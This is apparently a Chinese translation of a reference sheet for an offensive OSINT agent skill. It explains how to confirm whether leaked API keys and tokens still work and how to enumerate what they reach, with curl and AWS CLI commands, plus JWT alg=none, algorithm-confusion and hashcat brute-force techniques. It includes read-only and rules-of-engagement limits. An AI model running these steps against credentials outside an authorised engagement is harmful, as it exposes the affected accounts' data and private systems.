> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/offensive-osint/references/secret-validators.md](../../../../../skills/offensive-osint/references/secret-validators.md)

# 只读密钥验证器

> `offensive-osint` 技能的参考资料。原为单体 SKILL.md 的 §23（2026-05-02 重构以优化体积/加载效率）。

## 23. 只读密钥验证器

用这些方法确认已发现的凭证是否仍然有效。**只读，绝不进行破坏性操作。** 为每次验证打上 `detectability` 和 `checked_at`（UTC）标签。

### 23.1 Postman API Key（PMAK-*）

```
GET https://api.getpostman.com/me
Header: X-Api-Key: PMAK-<key>
```

- `200` → 有效；响应包含 `{user: {id, username, email}}`。
- `401` → 失效。
- 权限范围：对用户 Postman 账户的完整读取权限（collections、环境变量、历史记录）。
- 可检测性：低。

### 23.2 AWS Access Key

```
sts:GetCallerIdentity
```

使用 boto3：

```python
import boto3
sts = boto3.client('sts',
    aws_access_key_id='<AKIA...>',
    aws_secret_access_key='<secret>',
    region_name='us-east-1')
ident = sts.get_caller_identity()
# ident['Account'], ident['Arn'], ident['UserId']
```

- 有效 → 返回 Account ID + ARN + UserId。
- 无效 → `InvalidClientTokenId` 或 `SignatureDoesNotMatch`。
- ARN 范围：`:user/` 为 IAM 用户（权限较宽），`:assumed-role/` 为临时角色（权限较窄），`:root` 为账户根（不要验证你发现的 root 密钥）。
- 可检测性：**中等**（CloudTrail 会在账户 `<found>` 中记录 `GetCallerIdentity`）。

### 23.3 GitHub PAT

```
GET https://api.github.com/user
Header: Authorization: token <ghp_*>
```

- `200` → 有效；响应包含 `login`、`id`、`name`、`email`（若为公开）。
- 响应头 `X-OAuth-Scopes` 列出令牌的权限范围。`repo` 范围 = 对所有可访问仓库的写权限；`admin:org` = 组织管理员。
- `401` → 失效。
- 可检测性：低。

### 23.4 Slack Token

```
POST https://slack.com/api/auth.test
Header: Authorization: Bearer <xox*-*>
```

- `200` 且返回 `{"ok": true}` → 有效；响应包含 `team`、`team_id`、`user`、`user_id`。
- `200` 且返回 `{"ok": false, "error": "invalid_auth"}` → 失效。
- 可检测性：低。

### 23.5 Anthropic API Key

```
GET https://api.anthropic.com/v1/models
Headers:
  x-api-key: sk-ant-api03-...
  anthropic-version: 2023-06-01
```

- `200` → 有效；响应列出可用模型。
- `401` → 失效。
- `403` 且带 org_disabled → 密钥有效但组织已被禁用。
- 可检测性：低；用量会在 Anthropic Console 中对工作区所有者显示。

### 23.6 OpenAI API Key

```
GET https://api.openai.com/v1/models
Header: Authorization: Bearer sk-...
```

- `200` → 有效；列出模型（可能包括组织专属的微调模型）。
- `401` → 失效。
- `429` → 有效但配额耗尽。
- 可检测性：低；用量会在 OpenAI 仪表盘中显示。

### 23.7 npm Token

```
GET https://registry.npmjs.org/-/whoami
Header: Authorization: Bearer npm_<token>
```

- `200` 且返回 `{"username": "<user>"}` → 有效。
- `401` → 失效。
- 权限范围检查：`GET /-/npm/v1/tokens` 返回令牌的权限（read/publish）。
- 可检测性：低。

### 23.8 Atlassian API Token

```
GET https://<workspace>.atlassian.net/rest/api/3/myself
Auth: Basic <base64(email:ATATT3xFfGF0_...)>
```

- `200` → 有效；返回账户资料 + 邮箱。
- `401` → 失效。
- 需要 Workspace —— 从泄露的仓库 URL 或 Atlassian dork 结果中提取。
- 可检测性：低。

### 23.9 DataDog API + APP Key

```
GET https://api.datadoghq.com/api/v1/validate
Headers:
  DD-API-KEY: <api-key>
  DD-APPLICATION-KEY: <app-key>
```

- `200` → 两个密钥均有效。
- `403` → 任一密钥无效。
- 按区域的 URL 不同：`api.datadoghq.eu`、`api.us3.datadoghq.com` 等。
- 可检测性：低；会出现在 DataDog 审计日志中。

### 23.10 验证器输出 schema

```
{
  "status":          "verified_live" | "verified_dead" | "scope_restricted" |
                     "scope_unrestricted" | "validation_skipped_by_policy" |
                     "validation_unsupported" | "validation_failed_transient",
  "provider":        "postman" | "aws" | "github" | "slack" | "anthropic" | "openai" | "npm" | "atlassian" | "datadog",
  "account_id":      "<opaque>",
  "scope":           "<freeform>",
  "metadata":        {<provider-specific>},
  "checked_at":      "<UTC ISO8601>",
  "detectability":   "low" | "medium" | "high"
}
```

### 23.11 硬性规则

- 仅使用只读端点。
- 绝不用已验证的凭证去创建、修改、删除或发送任何内容。
- 为每次验证标注可检测性。
- 记录 `checked_at`（UTC）。
- 如果 RoE 禁止验证 → `validation_skipped_by_policy`，停止并记录。
- 对于 root AWS 密钥、具有基础设施写权限的 GitHub PAT 或管理员 Slack 令牌 —— 标记并交给操作者决定。

### 23.12 发现后的枚举工作流

验证确认密钥有效后，你通常想要枚举它能做什么。保持只读。

**AWS 访问密钥 —— IAM 枚举：**

```bash
export AWS_ACCESS_KEY_ID="AKIA..."
export AWS_SECRET_ACCESS_KEY="..."

# Identity (already done as part of validation)
aws sts get-caller-identity

# IAM-user details (only if ARN was :user/)
aws iam get-user
aws iam list-attached-user-policies --user-name $(aws iam get-user --query 'User.UserName' --output text)
aws iam list-user-policies --user-name $(aws iam get-user --query 'User.UserName' --output text)
aws iam list-groups-for-user --user-name $(aws iam get-user --query 'User.UserName' --output text)

# What can I actually do? (simulate-principal-policy for common dangerous actions)
aws iam simulate-principal-policy \
  --policy-source-arn $(aws sts get-caller-identity --query Arn --output text) \
  --action-names s3:ListAllMyBuckets ec2:DescribeInstances iam:ListUsers \
                 secretsmanager:ListSecrets ssm:DescribeParameters \
                 lambda:ListFunctions rds:DescribeDBInstances

# Read-only enumeration of common services (do not WRITE)
aws s3 ls
aws ec2 describe-instances --output table --query 'Reservations[*].Instances[*].[InstanceId,State.Name,Tags[?Key==`Name`].Value]'
aws secretsmanager list-secrets --query 'SecretList[*].Name'
aws ssm describe-parameters --query 'Parameters[*].Name'
aws lambda list-functions --query 'Functions[*].FunctionName'
aws rds describe-db-instances --query 'DBInstances[*].DBInstanceIdentifier'

# CloudTrail check — is logging on?
aws cloudtrail describe-trails

# Check MFA enforcement on the user
aws iam get-account-summary | jq '.SummaryMap.AccountMFAEnabled'
aws iam list-mfa-devices --user-name <username>
```

**GitHub PAT —— 仓库枚举：**

```bash
TOKEN="ghp_..."
H="Authorization: token $TOKEN"

# Scopes already captured from X-OAuth-Scopes header
curl -sk -m 10 -I -H "$H" https://api.github.com/user | grep -i 'X-OAuth-Scopes'

# All repos accessible (own + collaborator + org member)
curl -sk -m 10 -H "$H" "https://api.github.com/user/repos?affiliation=owner,collaborator,organization_member&per_page=100"

# Org memberships
curl -sk -m 10 -H "$H" "https://api.github.com/user/orgs"

# Per-org: members, repos, secrets (secrets endpoint is metadata-only — names not values)
ORG="<orgname>"
curl -sk -m 10 -H "$H" "https://api.github.com/orgs/$ORG/members"
curl -sk -m 10 -H "$H" "https://api.github.com/orgs/$ORG/repos?per_page=100"
curl -sk -m 10 -H "$H" "https://api.github.com/orgs/$ORG/actions/secrets"   # requires admin:org

# Per-repo workflow secrets (metadata)
REPO="<orgname/reponame>"
curl -sk -m 10 -H "$H" "https://api.github.com/repos/$REPO/actions/secrets"
```

**Slack 令牌 —— 工作区枚举：**

```bash
TOKEN="xoxb-..."
H="Authorization: Bearer $TOKEN"

# auth.test already validated
# Identity details
curl -sk -m 10 -H "$H" -X POST "https://slack.com/api/users.identity" | jq .

# What conversations can I see? (sweeping check; respects scope)
curl -sk -m 10 -H "$H" -X POST "https://slack.com/api/conversations.list?types=public_channel,private_channel,mpim,im&limit=200" | jq '.channels[] | {id, name, is_private}'

# Workspace info
curl -sk -m 10 -H "$H" -X POST "https://slack.com/api/team.info" | jq .

# User list (only if scope includes users:read)
curl -sk -m 10 -H "$H" -X POST "https://slack.com/api/users.list?limit=100" | jq '.members[] | {name, real_name, is_admin}'

# DO NOT: chat.postMessage, files.upload, conversations.invite, etc.
```

**JWT —— 完整研判工作流：**

```bash
JWT="eyJhbGciOiJIUzI1NiI..."

# Decode header
echo "$JWT" | cut -d. -f1 | base64 -d 2>/dev/null | jq .
# Look for: alg (none = critical, HS256/HS384/HS512 = symmetric, RS256/RS512 = asymmetric, ES256 = ECDSA)
# Look for: kid (key ID — possible JKU/X5U injection target)
# Look for: jku, x5u (JKU/X5U values — control these = sign attacker JWTs)

# Decode payload
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
# Look for: exp (expired = downgraded), iat, nbf
# Look for: sub, iss, aud (identity disclosure)
# Look for: roles, scopes, permissions (privilege markers)
# Look for: sensitive claims (email, employee ID, SSN, etc.)

# Algorithm-confusion test (RS→HS)
# If alg is RS256, try crafting an HS256 token signed with the public key as secret
# Tools: jwt_tool, jwt-cracker

# Brute-force HS256 secret (if HS256 + short-secret suspicion)
hashcat -m 16500 "$JWT" /path/to/wordlist.txt
# Or: john --format=HMAC-SHA256 jwt-hash.txt --wordlist=...

# Check `none` algorithm bypass
# Re-encode header with alg=none and empty signature; some libraries accept
NEW_JWT=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr -d '=' | tr '/+' '_-')
NEW_JWT="${NEW_JWT}.$(echo "$JWT" | cut -d. -f2)."
# Test against API
```

**Postman PMAK —— 工作区枚举：**

```bash
PMAK="PMAK-..."
H="X-Api-Key: $PMAK"

# /me already done (validation)
curl -sk -m 10 -H "$H" https://api.getpostman.com/me | jq '.user'

# Workspaces
curl -sk -m 10 -H "$H" https://api.getpostman.com/workspaces | jq '.workspaces[] | {id, name, type}'

# Per-workspace collections
WS="<workspace-id>"
curl -sk -m 10 -H "$H" "https://api.getpostman.com/workspaces/$WS" | jq '.workspace.collections[]'
curl -sk -m 10 -H "$H" "https://api.getpostman.com/workspaces/$WS" | jq '.workspace.environments[]'

# Per-collection requests (where the secrets often live)
COL="<collection-id>"
curl -sk -m 10 -H "$H" "https://api.getpostman.com/collections/$COL" | jq '.collection.item[]'
# Run secret catalog over the JSON

# Environments (env vars often contain creds)
ENV="<environment-id>"
curl -sk -m 10 -H "$H" "https://api.getpostman.com/environments/$ENV" | jq '.environment.values[] | {key, value}'
```

**Anthropic API 密钥 —— 用量枚举：**

```bash
KEY="sk-ant-api03-..."
H="x-api-key: $KEY"
A="anthropic-version: 2023-06-01"

# Models accessible
curl -sk -m 10 -H "$H" -H "$A" https://api.anthropic.com/v1/models | jq '.data[] | .id'

# Usage / quota (admin-scoped tokens only):
curl -sk -m 10 -H "$H" -H "$A" https://api.anthropic.com/v1/organizations/usage_report | jq .

# DO NOT: send actual completion requests against organization budget
```

**OpenAI API 密钥 —— 用量枚举：**

```bash
KEY="sk-..."
H="Authorization: Bearer $KEY"

# Models
curl -sk -m 10 -H "$H" https://api.openai.com/v1/models | jq '.data | length'

# Org info (if key has org scope)
curl -sk -m 10 -H "$H" https://api.openai.com/v1/organizations | jq .

# Files / fine-tunes (sometimes contain training data with PII)
curl -sk -m 10 -H "$H" https://api.openai.com/v1/files | jq .
curl -sk -m 10 -H "$H" https://api.openai.com/v1/fine_tuning/jobs | jq .
```

**通用密钥 —— 来源枚举：**

1. 找到消费该密钥的域名（密钥出现在 JS bundle 的哪里？bundle 从哪个 URL 提供？）。
2. 查看推断出的服务的 API 文档。
3. 如果密钥匹配已知正则，查找厂商专属的权限范围检查。
4. 如果是未知服务，在 GitHub 上搜索该密钥前缀（`gh search code "<prefix>" --type=code`）。
5. 在验证之前先确认权限范围；有些密钥在首次使用时就具有宽泛的写权限。

---
